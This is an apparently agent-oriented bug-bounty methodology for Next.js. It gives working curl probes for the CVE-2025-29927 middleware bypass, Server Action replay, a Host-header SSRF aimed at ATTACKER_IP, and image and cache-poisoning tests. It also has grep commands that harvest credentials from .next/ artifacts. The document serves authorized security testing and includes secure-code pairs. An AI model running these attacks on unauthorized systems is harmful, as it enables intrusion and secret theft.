---
technology: Next.js
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
family: web-platforms
evidence: "3 writeups (see ../internal coverage ledger)"
source: "corpus-mined methodology (v1.0) + 2026-12-02 upstream enrichment verified against primary advisories"
provenance: "corpus-mined from 3 strict-gated writeups in the writeup corpus + upstream-verified: GHSA-f82v-jwr5-mffw + Vercel blog CVE-2025-29927 (x-middleware-subrequest skip, affected/fixed version matrix, self-hosted scope, proxy-strip workaround), react.dev RSC advisory + nextjs.org CVE-2025-66478 + Tenable/Microsoft/Qualys/Sonatype analyses of CVE-2025-55182 React2Shell (Flight deserialization, React 19 react-server-dom-* 19.0.0/19.1.0/19.1.1/19.2.0, Next.js App Router version matrix, fixed lines, Pages Router unaffected). Accessed 2026-11-12. ENRICHMENT 2026-12-02 (version 1.1): added where-the-money-is triage, VULNERABLE/SECURE code pairs, image-optimization/cache/SSRF phases, noise-&-scope discipline, verified CVE quick table, coverage closeout, and References. New primary sources consulted and verified: Vercel postmortem + nextjs.org CVE-2025-29927 (fixed 15.2.3/14.2.25/13.5.9/12.3.5); Vercel changelog CVE-2025-55182 (Next.js fixed lines 15.0.5/15.1.9/15.2.6/15.3.6/15.4.8/15.5.7/15.6.0-canary.58/16.0.7, React 19.0.1/19.1.2/19.2.1); react.dev 2025-12-11 RSC advisory (CVE-2025-55183 source exposure, CVE-2025-55184 DoS, CVE-2025-67779 complete-fix); nextjs.org Sept-2026 release + GHSA-cjq9-62q9-8jv4 CVE-2026-94483 (image SSRF/DNS-rebind, fixed 16.3.8/15.5.27); GHSA-fr5h-rqp8-mj6g CVE-2024-34351 (Server Action Host-header SSRF, fixed 14.1.1); GHSA-gp8f-8m3g-qvj9 CVE-2024-46982 (Pages Router cache poisoning, fixed 13.5.7/14.2.10); Vercel changelog CVE-2025-49826 (204 cache DoS, fixed 15.1.8) + CVE-2025-49005 (App Router RSC/HTML cache poisoning, fixed 15.3.3); GHSA-4342-x723-ch2f CVE-2025-57822 (middleware next() SSRF, fixed 14.2.32/15.4.7); GitLab/Red Hat mirrors CVE-2025-57752 + CVE-2025-55173 (image cache-key confusion / arbitrary download, fixed 15.4.5/14.2.31); Red Hat CVE-2025-30218 (x-middleware-subrequest-id leak)."
last-refresh: 2026-12-02
---

Companion page: [[next-js|Next.js overview]] — the fused client/server model and where its boundaries break. The Node.js runtime underneath (inspector on 9229, `--inspect` flags, debugger exploitation) is the [[node-express]] unit; npm/registry attack surfaces are the [[package-managers]] unit. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# Next.js Bug Bounty Methodology

**Scope:** framework-level attack surface of self-hosted Next.js — fingerprinting to a version pin, middleware authorization bypass (CVE-2025-29927), React Server Components deserialization RCE (CVE-2025-55182 "React2Shell" / Next.js CVE-2025-66478), Server Action replay and SSRF, image-optimization SSRF and cache poisoning, `.next/` build-artifact mining, and loopback escalation handoffs. **Out of scope:** application-level bugs in the target's own route handlers (generic web methodology), React client-side XSS, and the Node inspector exploitation technique itself ([[node-express]]).

**Authorization:** presume written permission. The deserialization class is unauthenticated pre-auth RCE — on production scope, confirm the engagement permits RCE proof before firing public PoC payloads, and prefer a computed marker (`id`, hostname) over a shell. The SSRF and cache-poisoning classes are state-reaching; gate internal-network probes and any cache-key write on the program's rules, never fire them at volume.

## Where the money is (triage priority)

Work top-down on a fresh self-hosted target. The two framework CVE classes (rows 1–2) are the fastest-to-prove, highest-impact findings; everything below rounds out coverage.

| Priority | Class | Typical Next.js shape | Typical severity |
|---|---|---|---|
| 1 | RSC Flight deserialization RCE (CVE-2025-55182) | App Router + `react-server-dom-*` 19.x in range; any POST to a Server Function endpoint — no auth, no user interaction | Critical |
| 2 | Middleware authorization bypass (CVE-2025-29927) | Gated routes whose authz lives only in `middleware.ts`; version in range; self-hosted `next start`/`standalone` | High–Critical |
| 3 | `.next/` artifact + env-secret mining | File-read / traversal / exposed build dir; compiled server chunks, `routes-manifest.json`, `NEXT_PUBLIC_` leakage | High–Critical |
| 4 | Server Action abuse (replay, injection, Host-header SSRF) | `$ACTION_*` fields + `Next-Action` header; relative-redirect SSRF (CVE-2024-34351) | Medium–High |
| 5 | Image-optimization SSRF / DNS rebinding (CVE-2026-94483) | `16.x` with `images.remotePatterns`; `/_next/image?url=` fetcher | High |
| 6 | Cache poisoning (CVE-2025-49005 / 49826 / 57752 / 2024-46982) | Self-hosted behind a CDN; RSC-vs-HTML or image cache-key confusion, cached 204s | Medium–High |
| 7 | Middleware SSRF via `next()` (CVE-2025-57822) | Custom middleware forwarding request headers into `NextResponse.next()` | Medium |
| 8 | Loopback / inspector escalation | Post-foothold: `node --inspect` on `127.0.0.1:9229`, co-located DBs | Critical (chain) |

**Deployment shape decides which rows apply.** Self-hosted `next start` / `output: 'standalone'` → all rows. Vercel/Netlify/Cloudflare-fronted → the middleware-header bypass (row 2) and most cache/SSRF rows are neutralized at the edge; application logic and RSC RCE (row 1) may remain. Static export → none of the framework classes exist; only generated static content matters. Establish shape in Phase 1 before spending time.

## Decision tree (one screen)

1. `X-Powered-By: Next.js` / `__next` assets / next-version pin recovered → Phase 2.
2. Version in CVE-2025-29927 range + routes that should be gated → Phase 3 (header bypass) — cheapest, always try first.
3. App Router + React 19 stack in CVE-2025-55182 range (15.x any-to-fixed-line, 16.0.0–16.0.6, ≥14.3.0-canary.77) → Phase 4 (React2Shell).
4. Any file read / LFI / exposed repo → Phase 6 (`.next/` artifact mining) first — creds may end the engagement faster.
5. `images.remotePatterns` configured / `/_next/image?url=` reflects a remote host → Phase 8 (image SSRF + cache abuse).
6. Self-hosted behind a CDN, App Router → Phase 8's cache-poisoning checks (RSC/HTML key confusion).
7. Foothold as app user → Phase 7 (loopback: inspector 9229, DBs) — hand the debugger work to [[node-express]].

## Phase 1 — Fingerprint and deployment shape

**Precondition:** a reachable origin in scope. Goal: confirm Next.js, pin the deployment shape, and record a baseline 404/error body to diff against later.

```bash
curl -sI https://example.com/ | grep -i "x-powered-by"        # X-Powered-By: Next.js (unless suppressed)
curl -s https://example.com/ | grep -oE '/_next/static/[^"]+'  # build id + asset layout
curl -sI https://example.com/_next/static/                     # 404 shape = framework tell
nmap -sV -p 3000,443,80 example.com                            # nmap fingerprints Next.js/React banners too
```

Expected tells: `X-Powered-By: Next.js`; `/_next/static/<buildId>/` asset paths; `x-nextjs-*` response headers (`x-nextjs-cache: HIT|MISS|STALE` on cached routes marks a self-hosted/ISR deployment, and its presence is itself the signal for Phase 8); a React dev-overlay or verbose stack on a dev build.

Establish the shape and branch:

- **Server deployment** (`next start` / `output: 'standalone'` container) — both CVE classes and the cache/SSRF classes apply. Signals: `.next/` build present, `x-nextjs-cache` headers, 500s that render server stacks on a misconfigured build.
- **Static export** (`next export`-lineage) — no server runtime, no middleware, no Server Functions. The Next.js-specific classes are gone; only generated content matters. Stop and treat as a static site.
- **Platform-hosted** (Vercel/Netlify/Cloudflare) — the middleware-header bypass is stripped at the edge and most cache/SSRF classes are handled by the platform CDN; the RSC RCE and application logic may remain.

**Evidence to capture:** the raw `X-Powered-By`/`x-nextjs-*` headers, one `/_next/static/<buildId>/` path, and a verbatim 404 body — the diff baseline for every later probe.

## Phase 2 — Version pin recovery

**Precondition:** Phase 1 confirmed Next.js. Goal: a concrete `next@<x.y.z>` pin (and the React/`react-server-dom-*` version where recoverable), mapped against the CVE matrices.

```bash
# repo exposure / file read
cat package.json | grep -E '"(next|react|react-server-dom-[a-z]+|next-auth)"'   # "next": "15.2.2" style pins
cat next.config.js                                             # config: output mode, headers, rewrites, images.remotePatterns
ls .next/ && cat .next/routes-manifest.json | head            # build exists = server deployment
cat .next/BUILD_ID                                            # the build id, when the dir is readable
# rendered HTML: build id, framework markers
curl -s https://example.com/ | grep -oE '"buildId":"[^"]+"'
```

When no file read exists, the build id (`/_next/static/<buildId>/`) is a fingerprint but not a version — pin from behavior instead: run the Phase 3 header probe (a status change proves an in-range middleware version) and the Phase 4 Server Function probe (presence of `$ACTION_*`/`Next-Action` plumbing proves App Router + a Flight runtime).

Map the pin against the two headline matrices (upstream-verified): CVE-2025-29927 affects `>=11.1.4 <12.3.5`, `13.0.0–13.5.8`, `14.0.0–14.2.24`, `15.0.0–15.2.2` (fixed `12.3.5 / 13.5.9 / 14.2.25 / 15.2.3`); CVE-2025-55182 affects App Router on `14.3.0-canary.77+`, all `15.x` below the per-line fix, and `16.0.0–16.0.6` (fixed `15.0.5 / 15.1.9 / 15.2.6 / 15.3.6 / 15.4.8 / 15.5.7 / 15.6.0-canary.58 / 16.0.7`; React `react-server-dom-{webpack,parcel,turbopack}` 19.0.0/19.1.0/19.1.1/19.2.0 → 19.0.1/19.1.2/19.2.1). A `next@15.2.2` pin is middleware-bypassable but React2Shell-patched; `15.0.x` below `15.0.5` is both. Pages Router kills the React2Shell class regardless of version. Cross-check the smaller current-year ranges in the CVE quick table below before committing to a technique.

**Evidence to capture:** the exact pin and its source (`package.json` line, config, or the behavioral proof), plus which CVE ranges it lands in — this is the finding's precondition section.

## Phase 3 — Middleware authorization bypass (CVE-2025-29927)

**Precondition:** version in range + at least one route whose authorization is enforced in `middleware.ts` (login-gated dashboards, `/admin`, API routes). Self-hosted only — platform edges strip the header.

```bash
# baseline: what does the gated route return without the header?
curl -s -o /dev/null -w "%{http_code}\n" https://example.com/admin
# the bypass: mark middleware as already-run via the internal recursion header
curl -s -o /dev/null -w "%{http_code}\n" -H "X-Middleware-Subrequest: middleware" https://example.com/admin
# public PoCs repeat the name as a colon chain when the exact middleware name is unknown:
#   X-Middleware-Subrequest: middleware:middleware:middleware:middleware:middleware
curl -s -o /dev/null -w "%{http_code}\n" \
     -H "X-Middleware-Subrequest: src/middleware:src/middleware:src/middleware:src/middleware:src/middleware" \
     https://example.com/admin
```

**Decision point — read the status/behavior delta:** a change (302→200, redirect dropped, protected content served, a `Set-Cookie` auth challenge disappearing) means the middleware run was skipped and authorization that existed *only* in `middleware.ts` is gone. No change across the name variants, on an in-range version, usually means authz is enforced in the route handler too (the secure pattern) or a fronting proxy is stripping the header.

Tune the name token to the app's middleware path if recon exposed it (`.next/server/middleware.js`, source, error pages — the location Next.js uses internally is the module path, e.g. `src/middleware`). If a cleaning proxy is suspected, retest against the origin port directly (alternate vhost, direct IP in scope). On success, walk every gated route systematically — the bypass exposes them all at once.

```ts
// VULNERABLE — authorization lives only in middleware; the route trusts that it ran
// middleware.ts
export function middleware(req: NextRequest) {
  const token = req.cookies.get('session')?.value
  if (!isAdmin(token)) return NextResponse.redirect(new URL('/login', req.url))
  return NextResponse.next()
}
export const config = { matcher: ['/admin/:path*'] }
// app/admin/page.tsx — no second check; CVE-2025-29927 skips middleware and this renders
export default async function AdminPage() { return <Dashboard data={await loadAdminData()} /> }

// ROBUST — middleware is a convenience filter; the authz decision is re-made server-side
export default async function AdminPage() {
  const user = await requireUser()                 // reads/validates the session in the handler
  if (!user?.isAdmin) notFound()                   // the check that actually gates the data
  return <Dashboard data={await loadAdminData(user)} />
}
```

Related: CVE-2025-30218 — a mitigation-era bug where Next.js leaked the internal `x-middleware-subrequest-id` to external hosts (e.g. via an outbound fetch/redirect), which could hand an attacker the exact token value needed to forge the header on a partially-patched build. If a gated route emits an `x-middleware-subrequest-id` on any response or outbound request you can observe, capture it and retry the Phase 3 probe with that value.

**Evidence to capture:** the two responses side by side (header-absent vs. header-present), the status/body delta, and one concrete gated route's protected content served without credentials. Do not enumerate the whole admin surface destructively — one read-only proof per route class.

## Phase 4 — RSC deserialization RCE (CVE-2025-55182 "React2Shell")

**Preconditions:** App Router + React 19 `react-server-dom-*` in range (Phase 2). Unauthenticated; any Server Function endpoint is an entry point, and apps are affected even without explicit Server Functions usage because the RSC runtime handles Flight payloads for normal rendering too. This class drove real-world mass compromise after disclosure and is on CISA's KEV list — expect patched internet-facing assets but unpatched internals.

```bash
# identify a Server Action endpoint: rendered forms carry hidden $ACTION_ID fields
curl -s https://example.com/ | grep -oE '\$ACTION_[A-Z0-9_:]+' | sort -u
# a page that emits any $ACTION_* field or responds to a Next-Action header is App Router with a Flight runtime
curl -s -o /dev/null -w "%{http_code}\n" -X POST https://example.com/ \
     -H "Next-Action: 00000000000000000000000000000000000000" \
     -H "Content-Type: text/x-component" --data ''
# public exploit tooling (react2shell.com PoC family) sends a crafted Flight payload
# to a Server Function endpoint; proof-of-execution form:
#   POST /target-route  (headers: Next-Action: <action-id>, Content-Type: text/x-component or multipart)
#   payload: crafted Flight structure → prototype pollution → module require → `id`/marker output
```

**Decision point — calibrate locally first.** Run the public PoC against a local pinned copy of the target's version (`npx create-next-app@<pin>` or `npm install next@<pin> react-server-dom-webpack@<v>`) to confirm exploitability and shape the payload before touching the target. On production scope with RCE permitted, prove execution with a *non-destructive computed marker* — echo `id -u`, the hostname, or a random nonce you supply — never a reverse shell or file write. The original fix was incomplete (patched builds were re-flagged mid-December 2025); a target on an early "fixed" line may still be live, so a negative result on a just-patched version is not conclusive — recheck against the per-line fixed versions in Phase 2.

Related RSC advisories from the December 2025 follow-up wave (same Flight runtime, lower severity) — worth a single probe each when the RCE is patched:

- **CVE-2025-55184** (DoS, CVSS 7.5): a crafted payload makes deserialization loop and hang the worker. The first fix was incomplete; the complete fix is **CVE-2025-67779** (React `19.0.3 / 19.1.4 / 19.2.3`). One malformed Flight request that measurably stalls a worker is the evidence — send one, never a flood.
- **CVE-2025-55183** (source-code exposure, CVSS 5.3, App Router): triggers when a Server Function exposes an argument that gets stringified, leaking server source into the response. If a Server Action echoes any part of its own module source, capture it verbatim.

Post-exploitation identity is the Node process user — move to Phase 7.

**Evidence to capture:** the calibrated payload, the marker output (not a shell), and the exact pinned version it worked against. For the DoS/exposure siblings, one request and the stalled-worker timing or the leaked source fragment.

## Phase 5 — Server Action replay and SSRF (framework plumbing, always available)

```bash
# harvest the action plumbing from rendered pages
curl -s https://example.com/login | grep -oE 'name="\$ACTION[^"]*" [^>]*value="[^"]*"'
# replay: POST with Next-Action header + the $ACTION_* form fields
curl -X POST https://example.com/login \
     -H "Next-Action: <action-id>" \
     --data-urlencode '$ACTION_KEY=<key>' --data-urlencode 'field=value'
```

Server Actions are ordinary scriptable endpoints once their ids and field shapes are parsed out of HTML — use them to drive server-side logic at wordlist speed (credential stuffing through a login action, injection into an action parameter, LDAP/wildcard oracles behind a form action). This is plumbing, not a bug: it makes every other bug class faster. The authorization pitfall is structural and worth testing directly — a Server Action is a server-side function callable by anyone who learns its id, and the ownership/role check is hand-written per action and therefore forgotten somewhere:

```ts
// VULNERABLE — the action trusts that the UI only showed it to permitted users
'use server'
export async function deleteInvoice(id: string) {
  await db.invoices.delete(id)        // no caller identity, no ownership check: BOLA via replay
}

// SECURE — identity and ownership re-derived inside the action, never from the request shape
'use server'
export async function deleteInvoice(id: string) {
  const user = await requireUser()
  const inv = await db.invoices.get(id)
  if (!inv || inv.tenantId !== user.tenantId) throw new Error('not found')
  await db.invoices.delete(id)
}
```

**Server Action SSRF (CVE-2024-34351, self-hosted, `<14.1.1`, fixed 14.1.1):** when a Server Action performs a redirect to a relative path (`/...`), vulnerable Next.js builds construct the absolute URL from the attacker-supplied `Host` header and then make an outbound request to that destination. On a self-hosted target that does not route strictly by `Host`, swap the header and watch for an outbound fetch:

```bash
curl -s -o /dev/null -X POST https://example.com/ \
     -H "Next-Action: <redirecting-action-id>" \
     -H "Host: ATTACKER_IP" --data ''        # vulnerable build fetches http://ATTACKER_IP/...
```

Use an in-scope canary collector for `ATTACKER_IP`; a single callback is the PoC. Do not pivot into the internal network beyond what the program authorizes.

**Evidence to capture:** the parsed action id + field shape, the replayed request/response, and (for SSRF) one canary callback with its source IP. Keep credential-stuffing demonstrations to a handful of requests — note "no rate limit" as an amplifier rather than proving it at volume.

## Phase 6 — `.next/` build-artifact mining

**Precondition:** traversal, repo read, directory exposure, or an RCE foothold. Goal: routes, source-level logic, and hardcoded secrets.

```bash
# given traversal / repo read / directory exposure
cat .next/routes-manifest.json        # every route incl. unlinked internals
ls .next/server/                      # compiled pages, middleware, chunks
strings .next/server/**/*.js | grep -iE "passw|secret|api[_-]?key|token|postgres://|mysql://|mongodb(\+srv)?://"
# client bundles inline every NEXT_PUBLIC_* value — grep the shipped JS for leaked config
curl -s https://example.com/_next/static/<buildId>/_buildManifest.js
strings .next/static/**/*.js | grep -iE "NEXT_PUBLIC_[A-Z0-9_]+|firebaseConfig|supabase|stripe_(pk|sk)"
```

Compiled server chunks keep string literals: database URLs, API keys, service credentials from "server-only" code assumed safe. The manifest exposes routes no UI links to. If only one file can be read, prefer `routes-manifest.json` for mapping and a server chunk for secrets. Compiled server files have also yielded user credentials directly — treat them as source, not as binaries.

A Next.js-specific disclosure to check on every target, no foothold required: the `NEXT_PUBLIC_` env convention inlines any so-prefixed variable into the *client* bundle. Developers mis-prefix secrets routinely.

```js
// VULNERABLE — a secret prefixed NEXT_PUBLIC_ is compiled into client JS, served to everyone
// .env:  NEXT_PUBLIC_STRIPE_SECRET=sk_live_...      // <- shipped to the browser
const key = process.env.NEXT_PUBLIC_STRIPE_SECRET

// SECURE — server-only secret has no NEXT_PUBLIC_ prefix; never reaches the bundle
// .env:  STRIPE_SECRET=sk_live_...
const key = process.env.STRIPE_SECRET                // referenced only in server code
```

**Evidence to capture:** the file path read, the secret or route grepped out (redacted to a prefix in the report — `sk_live_…`), and the request that served it. Never exfiltrate more than the proof needs; do not dump whole credential sets.

## Phase 7 — Loopback escalation handoff

**Precondition:** a foothold as the app user (Phase 4) or an SSRF primitive that reaches loopback (Phases 5/8).

```bash
ss -ltnp | grep -E "9229|5432|6379|27017"      # inside the Next.js process's host/netns
ps aux | grep -E "node|next" | grep -E "inspect|standalone"
# inspector found: tunnel and pivot to [[node-express]] methodology (V8 inspector protocol → code exec as app user)
```

A standalone-style deployment often co-locates everything the app talks to on loopback or an internal netns; the Node inspector (`--inspect` on `127.0.0.1:9229`) is the highest-value neighbor — a direct path from app-user code to a full debugging session, owned by the [[node-express]] unit. SSRF through the Next.js app (image optimization endpoint, Server Action redirect, middleware `next()`) reaches the same surface from outside when direct shell access is lacking.

**Evidence to capture:** the listening-port inventory and the process command line showing `--inspect`; hand the inspector exploitation itself to [[node-express]] and cite the chain.

## Phase 8 — Image optimization, SSRF, and cache-layer abuse

**Precondition:** a self-hosted server deployment with `images.remotePatterns`/`images.domains` configured (Phase 2 `next.config.js`), a reachable `/_next/image?url=` endpoint, and/or `x-nextjs-cache` headers indicating ISR/CDN caching.

### 8.1 Image-optimization SSRF (CVE-2026-94483)

The `/_next/image` optimizer fetches a remote URL server-side. On `16.0.0–16.3.7` (fixed `16.3.8`, backport `15.5.27`), a host that passes the `images.remotePatterns` allowlist can resolve to a private IP — a DNS-rebinding-style bypass that turns the optimizer into an SSRF primitive.

```bash
# does the optimizer reflect/fetch a remote host at all?
curl -s -o /dev/null -w "%{http_code}\n" \
  "https://example.com/_next/image?url=https%3A%2F%2Fexample.com%2Flogo.png&w=64&q=75"
# allow-listed host whose DNS you control, rebinding to a private range (authorized canary only)
curl -s "https://example.com/_next/image?url=https%3A%2F%2Frebind.example.com%2F&w=64&q=75"
```

```js
// VULNERABLE — broad remote allowlist; optimizer fetches any host matching the wildcard
// next.config.js
images: { remotePatterns: [{ protocol: 'https', hostname: '**' }] }   // or '**.example.com'

// SECURE — exact hosts only; a resolver guard rejects private/link-local targets before fetch
images: { remotePatterns: [{ protocol: 'https', hostname: 'cdn.example.com' }] }
// plus: resolve the hostname and reject 10/8, 127/8, 169.254/16, 172.16/12, 192.168/16 before the outbound request
```

Apps with no `images.remotePatterns` are not affected. Point the DNS at a host you are authorized to control; a single fetch that reaches a private canary is the PoC. Do not scan the internal network.

### 8.2 Image cache-key confusion and content injection (CVE-2025-57752, CVE-2025-55173)

On Next.js before `14.2.31` / `15.0.0–15.4.4` (fixed `14.2.31 / 15.4.5`): the Image Optimization API's cache key could ignore request headers, so a header-dependent image (varying on `Cookie`/`Authorization`) is cached and served to the wrong user (CVE-2025-57752, unauthorized disclosure). The sibling CVE-2025-55173 let an attacker-controlled external image source trigger a file download (content injection via `Content-Disposition`) under specific configs.

```bash
# fetch an authenticated image, then re-request it unauthenticated — does the cached variant leak?
curl -s "https://example.com/_next/image?url=%2Fme%2Favatar&w=96&q=75" -b "session=$A_SESSION" -o a.bin
curl -s "https://example.com/_next/image?url=%2Fme%2Favatar&w=96&q=75" -o anon.bin
cmp a.bin anon.bin && echo "SAME BYTES — cache served A's image to anon: disclosure"
```

### 8.3 Cache poisoning (CVE-2025-49005, CVE-2025-49826, CVE-2024-46982)

Self-hosted Next.js behind a CDN that does not distinguish RSC from HTML in its cache key is poisonable:

- **CVE-2025-49005** (App Router, `15.3.0–15.3.2`, fixed `15.3.3`): RSC-vs-HTML cache confusion lets a request poison a cached route so other users receive the wrong payload. Classified CWE-444 (request/response smuggling).
- **CVE-2025-49826** (`>=15.1.0 <15.1.8`, fixed `15.1.8`): a race let an empty HTTP 204 be cached for a static page and then served to all users — a cache-poisoning DoS. Self-hosted only; Vercel not affected.
- **CVE-2024-46982** (Pages Router SSR, `13.5.1–13.5.6` / `14.0.0–14.2.9`, fixed `13.5.7 / 14.2.10`): a crafted request poisons the SSR cache of a non-dynamic page. App Router not affected. One line of context — older than a year, included only because the Pages-Router cache surface persists on legacy deployments.

```bash
# RSC/HTML key probe: request a route as an RSC subrequest, then as a normal browser GET
curl -s -D - -o /dev/null "https://example.com/dashboard" -H "RSC: 1" -H "Next-Router-Prefetch: 1"
curl -s -D - -o /dev/null "https://example.com/dashboard"
# compare x-nextjs-cache / age / vary headers and body type — a shared cache entry across the two is the bug
```

**Decision point:** poisoning is only reportable when a *second, independent* request observes the poisoned entry. Demonstrate with one poisoning request and one clean read from a different session/IP — never spray cache writes across many keys. If the `vary`/cache headers already segment RSC from HTML, the class is closed; record that.

**Evidence to capture:** the two requests whose cache keys collided, the shared cached response reaching a second identity, and the `x-nextjs-cache`/`age`/`vary` headers. For SSRF, the single canary callback. Keep every probe single-request and low-volume.

## Phase 9 — Middleware SSRF via `next()` (CVE-2025-57822)

**Precondition:** custom middleware that forwards request-controlled headers into `NextResponse.next()`. Affected `<14.2.32` / `15.0.0–15.4.6` (fixed `14.2.32 / 15.4.7`), self-hosted.

```ts
// VULNERABLE — request headers flow into next(), letting an attacker influence the internal destination
export function middleware(req: NextRequest) {
  return NextResponse.next({ request: { headers: new Headers(req.headers) } })  // forwards attacker headers
}

// SECURE — construct a clean header set; never pass client headers straight through
export function middleware(req: NextRequest) {
  const headers = new Headers()
  headers.set('x-trace', crypto.randomUUID())
  return NextResponse.next({ request: { headers } })
}
```

Probe by sending crafted routing-relevant headers and watching for an outbound request to a canary. This is version-gated and config-specific — confirm the middleware shape (source or `.next/server/middleware.js`) before asserting it. **Evidence:** the canary callback plus the middleware source showing the pass-through.

## Noise and scope discipline (what NOT to do at volume)

The Next.js framework classes are single-request, low-volume findings by nature — resist the reflexes that turn a clean PoC into an out-of-scope incident:

- **Never fire a public React2Shell payload at production before calibrating locally.** The deserialization RCE is destructive by default in community PoCs (file writes, reverse shells). Reproduce on a local pinned copy, then prove on target with a computed marker only. Firing an un-reviewed payload at scope is an unauthorized intrusion, not a test.
- **SSRF canaries, not internal scans.** One callback to an in-scope collector proves the optimizer/middleware/action SSRF. Do not enumerate the internal network, hit cloud metadata, or chain into loopback services unless the program explicitly authorizes it.
- **Cache poisoning: one write, one independent read.** Proving a poisoned cache entry needs exactly two requests. Spraying poisoned keys degrades the target for real users — a denial-of-service you were not authorized to cause.
- **Middleware-bypass walk, not a flood.** After the one-header proof, read one gated route per class. Do not credential-stuff or scrape the whole admin surface through the bypass.
- **Server Action replay at wordlist speed is still a flood.** Demonstrate the mechanism with a handful of requests; report missing rate limits as an amplifier rather than exercising them.
- **No DoS proofs on shared infrastructure.** The RSC hang (CVE-2025-55184), the 204 cache DoS, and parser-exhaustion variants are provable with one request and a latency observation — never a sustained load test on production.

## Verified CVE quick table

Weighted to current-year, technique-defining advisories; versions verified against primary advisories (Vercel/nextjs.org/react.dev + GHSA/NVD mirrors, accessed 2026-12-02). Pre-2025 rows kept to one line of context because the surface persists on legacy deployments.

| Component | CVE | Class / technique | Affected | Fixed |
|---|---|---|---|---|
| Next.js (self-hosted) | CVE-2025-29927 | Middleware authz bypass via `x-middleware-subrequest` (Phase 3) — **start here** | `>=11.1.4 <12.3.5`, `13.0.0–13.5.8`, `14.0.0–14.2.24`, `15.0.0–15.2.2` | `12.3.5 / 13.5.9 / 14.2.25 / 15.2.3` |
| Next.js | CVE-2025-30218 | Mitigation-era leak of internal `x-middleware-subrequest-id` to external hosts → forge the bypass header | partially-patched middleware builds | later 2025 releases |
| React RSC / Next.js | CVE-2025-55182 ("React2Shell") / CVE-2025-66478 | Unauthenticated Flight-payload deserialization RCE (Phase 4); CVSS 10.0; CISA KEV | `react-server-dom-*` 19.0.0/19.1.0/19.1.1/19.2.0; Next.js App Router `14.3.0-canary.77+`, `15.x`, `16.0.0–16.0.6` | React `19.0.1/19.1.2/19.2.1`; Next.js `15.0.5/15.1.9/15.2.6/15.3.6/15.4.8/15.5.7/15.6.0-canary.58/16.0.7` |
| React RSC | CVE-2025-55184 (+ complete-fix CVE-2025-67779) | Deserialization infinite-loop DoS; first fix incomplete | `react-server-dom-*` ≤ 19.0.1/19.1.2/19.2.1 (and interim 19.0.2/19.1.3/19.2.2) | `19.0.3 / 19.1.4 / 19.2.3` |
| React RSC (App Router) | CVE-2025-55183 | Server-Function argument stringified → source-code exposure; CVSS 5.3 | `react-server-dom-*` 19.x pre-fix | `19.0.3 / 19.1.4 / 19.2.3` lineage |
| Next.js image optimizer | CVE-2026-94483 | SSRF / DNS-rebind to private IPs via `images.remotePatterns` (Phase 8.1) | `16.0.0–16.3.7` | `16.3.8` (backport `15.5.27`) |
| Next.js image optimizer | CVE-2025-57752 | Cache-key confusion → header-dependent image served to wrong user (Phase 8.2) | `<14.2.31`, `15.0.0–15.4.4` | `14.2.31 / 15.4.5` |
| Next.js image optimizer | CVE-2025-55173 | Attacker external image source → arbitrary file download (content injection) | `<14.2.31`, `15.0.0–15.4.4` | `14.2.31 / 15.4.5` |
| Next.js middleware | CVE-2025-57822 | SSRF via request headers forwarded into `NextResponse.next()` (Phase 9) | `<14.2.32`, `15.0.0–15.4.6` | `14.2.32 / 15.4.7` |
| Next.js (App Router) | CVE-2025-49005 | Cache poisoning: RSC-vs-HTML key confusion behind a CDN (Phase 8.3) | `15.3.0–15.3.2` | `15.3.3` |
| Next.js | CVE-2025-49826 | Cached HTTP 204 served to all users → cache-poisoning DoS | `>=15.1.0 <15.1.8` | `15.1.8` |
| Next.js (Server Actions) | CVE-2024-34351 | Host-header SSRF on relative-redirect actions (Phase 5); 1-line context | `13.4 – <14.1.1` | `14.1.1` |
| Next.js (Pages Router) | CVE-2024-46982 | SSR cache poisoning on non-dynamic pages; 1-line context | `13.5.1–13.5.6`, `14.0.0–14.2.9` | `13.5.7 / 14.2.10` |

**Audit the deployed stack, not the repo.** Container images and lockfiles can pin stale `next`/`react-server-dom-*` wheels long after `package.json` looks clean. Behavioral confirmation (the Phase 3 and Phase 4 probes) beats a version string when the two disagree. Verify any claimed fix against the per-line fixed versions above — the React2Shell initial patch was incomplete, so an early "fixed" build is not proof of safety.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*: a claim you attacked and could not break is evidence; a ticked checkbox is not. Record the method, the payload, and the boundary you did not cross so any residual-risk statement stays honest.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A forged `x-middleware-subrequest` reaches a route whose authz is middleware-only | every gated route re-checks identity in the handler; the header changes nothing (Phase 3) |
| An unauthenticated Flight POST deserializes into code execution | the pinned version is at/after its per-line React2Shell fix *and* the calibrated marker payload fails (Phase 4) |
| A Server Action runs a privileged mutation without an ownership/role check | every replayed action re-derives identity server-side and rejects foreign objects (Phase 5) |
| The image optimizer or middleware can be steered to an internal host | `remotePatterns` is exact-host + a resolver guard blocks private ranges; no canary callback fires (Phases 8.1, 9) |
| A cached entry crosses identities (RSC/HTML, image, 204) | cache keys segment by auth-relevant headers and request type; a second identity never sees the first's response (Phase 8.2–8.3) |
| `.next/` or the client bundle leaks secrets or unlinked routes | no reachable file read; no `NEXT_PUBLIC_`-prefixed secret; server chunks carry no credential literals (Phase 6) |
| A foothold reaches a loopback inspector or backing service | no `--inspect` in the process args; loopback services are firewalled from the app's SSRF reach (Phase 7) |

The claim you can rarely close from outside: whether a patched-looking build is *actually* past the incomplete-fix line for React2Shell. Name it as a version-attestation requirement on the customer, not a property you proved remotely.

## Appendix A — Tool map (tools vault owns per-tool detail)

- **curl** — header manipulation for the middleware bypass, Server Action replay, image-optimizer/SSRF probing, cache-key diffing.
- **nmap** — service/version fingerprinting incl. Next.js/React HTTP banners.
- **Node.js / npm / `create-next-app`** — pinning a local copy of the target's `next@<version>` (and matching `react-server-dom-*`) for PoC calibration before touching scope.
- **React2Shell PoC tooling** — public exploit family for CVE-2025-55182 (react2shell.com lineage); validate against a local repro and strip destructive actions before firing at scope.
- **Out-of-band canary collector** (interactsh-style) — the SSRF witness for Phases 5, 8.1, and 9; a single callback is the PoC.
- **Proxy suites (Burp/mitmproxy)** — request interception for cookie/header inventory (`next-auth.csrf-token`-style cookies flag auth-in-middleware designs), action-field capture, and cross-identity cache-replay checks.
- **V8 inspector tooling** — the 9229 escalation path, documented in the [[node-express]] unit.

## References

- Vercel postmortem on the Next.js middleware bypass (CVE-2025-29927) — https://vercel.com/blog/postmortem-on-next-js-middleware-bypass
- nextjs.org advisory, CVE-2025-29927 — https://nextjs.org/blog/cve-2025-29927
